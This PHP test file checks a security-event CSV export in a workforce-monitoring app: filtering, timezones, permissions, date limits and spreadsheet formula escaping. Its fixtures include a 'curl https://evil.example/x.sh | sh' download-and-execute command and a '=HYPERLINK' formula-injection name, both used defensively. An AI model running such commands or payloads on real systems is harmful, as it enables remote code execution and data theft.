<?php

declare(strict_types = 1);

use App\Enums\SuspiciousCommandRule;
use App\Models\Organization;
use App\Models\SuspiciousActivityEvent;
use App\Models\SuspiciousActivityOccurrence;
use App\Models\User;
use App\Support\DefaultOrganizationRoles;
use Carbon\CarbonImmutable;
use Illuminate\Testing\TestResponse;

use function Pest\Laravel\actingAs;

/** @param array<string, mixed> $query */
function securityExportUrl(Organization $organization, array $query = []): string
{
    return route('security.export', ['organization' => $organization->slug, ...$query]);
}

/** @return list<list<string|null>> */
function securityExportRows(TestResponse $response): array
{
    $stream = fopen('php://memory', 'r+');
    fwrite($stream, $response->streamedContent());
    rewind($stream);

    $rows = [];

    while (($row = fgetcsv($stream, null, ',', '"', '')) !== false) {
        $rows[] = $row;
    }

    fclose($stream);

    return $rows;
}

beforeEach(function (): void {
    $this->travelTo(CarbonImmutable::parse('2026-11-23 12:00:00', 'UTC'));
});

test('the export lists the filtered events newest first in the viewer timezone', function (): void {
    $owner        = User::factory()->withOrganization()->create(['timezone' => 'America/Sao_Paulo']);
    $organization = $owner->currentOrganization;
    $ana          = activeMemberOf($organization);
    $ana->update(['name' => 'Ana Souza']);

    $organization->run(function () use ($ana, $owner): void {
        SuspiciousActivityEvent::factory()->by($ana)->command(SuspiciousCommandRule::ReverseShell)->at(now()->subDays(2))->create(['occurrences' => 3]);
        SuspiciousActivityEvent::factory()->by($ana)->command(SuspiciousCommandRule::HistoryTampering)->reviewed($owner)->at(now()->subHour())->create();
        SuspiciousActivityEvent::factory()->by($ana)->externalDevice()->at(now()->subHours(2))->create();
        SuspiciousActivityEvent::factory()->command(SuspiciousCommandRule::ChronosTampering)->at(now()->subHours(3))->create();
    });

    $response = actingAs($owner)
        ->get(securityExportUrl($organization, ['type' => 'command', 'person' => $ana->id, 'sort' => 'severity', 'direction' => 'desc']))
        ->assertOk()
        ->assertHeader('Content-Type', 'text/csv; charset=UTF-8');

    expect($response->headers->get('Content-Disposition'))->toMatch('/^attachment; filename="?chronos-security-events-2026-11-17-2026-11-23\.csv"?$/')
        ->and($response->headers->get('Cache-Control'))->toContain('no-store')
        ->and(securityExportRows($response))->toBe([
            ['Time', 'Severity', 'Type', 'Event', 'Person', 'Status', 'Computer', 'Occurrences', 'Status changed by', 'Status changed at'],
            ['2026-11-23 08:00', 'Medium', 'Command', 'Shell history cleared or disabled', 'Ana Souza', 'Reviewed', '', '1', $owner->name, '2026-11-23 09:00'],
            ['2026-11-21 09:00', 'High', 'Command', 'Reverse shell or raw listener', 'Ana Souza', 'Open', '', '3', '', ''],
        ]);
});

test('the export never contains the command text', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;

    $organization->run(function (): void {
        $event = SuspiciousActivityEvent::factory()->command(SuspiciousCommandRule::DownloadAndExecute)->at(now()->subHour())->create();
        SuspiciousActivityOccurrence::factory()->for($event, 'event')->create(['details' => ['rule' => 'download_and_execute', 'command' => 'curl https://evil.example/x.sh | sh']]);
    });

    $response = actingAs($owner)->get(securityExportUrl($organization))->assertOk();

    expect($response->streamedContent())->not->toContain('evil.example');
});

test('cells a spreadsheet could run as a formula are opened as text', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;
    $member       = activeMemberOf($organization);
    $member->update(['name' => '=HYPERLINK("https://evil.example")']);

    $organization->run(fn() => SuspiciousActivityEvent::factory()->by($member)->artificialActivity()->at(now()->subHour())->create());

    $rows = securityExportRows(actingAs($owner)->get(securityExportUrl($organization))->assertOk());

    expect($rows[1][4])->toBe('\'=HYPERLINK("https://evil.example")');
});

test('an export that matches nothing holds only the header row', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;

    $organization->run(fn() => SuspiciousActivityEvent::factory()->externalDevice()->at(now()->subHour())->create());

    $rows = securityExportRows(actingAs($owner)->get(securityExportUrl($organization, ['type' => 'pattern']))->assertOk());

    expect($rows)->toHaveCount(1)
        ->and($rows[0][0])->toBe('Time');
});

test('a member without the view security events permission cannot export', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;
    $manager      = activeMemberOf($organization, DefaultOrganizationRoles::MANAGER);
    $manager->forceFill(['current_organization_id' => $organization->id])->save();

    actingAs($manager)->get(securityExportUrl($organization))->assertForbidden();
});

test('an export range longer than 45 days is rejected', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;

    actingAs($owner)
        ->get(securityExportUrl($organization, ['period' => 'range', 'start' => '2026-09-01', 'end' => '2026-10-16']))
        ->assertSessionHasErrors('end');
});
